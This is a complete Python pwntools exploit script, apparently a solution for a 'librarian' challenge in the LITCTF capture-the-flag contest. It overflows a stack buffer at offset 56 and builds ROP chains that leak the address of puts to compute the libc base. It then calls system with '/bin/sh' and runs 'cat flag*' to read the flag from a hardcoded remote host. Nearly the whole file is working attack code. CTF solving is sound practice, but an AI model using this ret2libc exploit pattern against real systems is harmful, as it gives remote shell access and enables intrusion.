#!/usr/bin/env python3
from pwn import *
import argparse
import re


def main():
    parser = argparse.ArgumentParser(description="Exploit LITCTF librarian")
    parser.add_argument("--host", default="136.115.87.65")
    parser.add_argument("--port", type=int, default=31782)
    parser.add_argument("--binary", default="./main (8)")
    parser.add_argument("--local", action="store_true")
    args = parser.parse_args()

    context.binary = elf = ELF(args.binary, checksec=False)
    context.log_level = "error"

    offset = 56
    pop_rdi = elf.symbols["pop_gag"]
    ret = 0x40101a

    # Remote libc identified from leaked puts/read/setbuf/__libc_start_main:
    # libc6_2.43-2ubuntu2.3_amd64.so, build-id 240c8909736b31f963346aca80667fd00c551e32
    libc_puts = 0x8EAE0
    libc_system = 0x5C560
    libc_binsh = 0x1DB799

    io = process(args.binary) if args.local else remote(args.host, args.port)

    io.recvuntil(b"check out?\n")
    leak_payload = flat(
        b"A" * offset,
        pop_rdi,
        elf.got["puts"],
        elf.plt["puts"],
        elf.symbols["main"],
    )
    io.sendline(leak_payload)

    data = io.recvuntil(b"Welcome", timeout=5)
    leak = data.split(b"Invalid book\n")[-1].split(b"\nWelcome")[0]
    puts_addr = u64(leak.ljust(8, b"\x00"))
    libc_base = puts_addr - libc_puts

    io.recvuntil(b"check out?\n")
    shell_payload = flat(
        b"A" * offset,
        ret,  # stack alignment
        pop_rdi,
        libc_base + libc_binsh,
        libc_base + libc_system,
    )
    io.sendline(shell_payload)
    io.sendline(b"cat flag* /flag* 2>/dev/null")
    out = io.recvall(timeout=5)

    match = re.search(rb"[A-Za-z0-9_]+CTF\{[^\n}]+\}", out)
    if match:
        print(f"[+] FLAG: {match.group(0).decode()}")
    else:
        print(out.decode(errors="replace"))


if __name__ == "__main__":
    main()
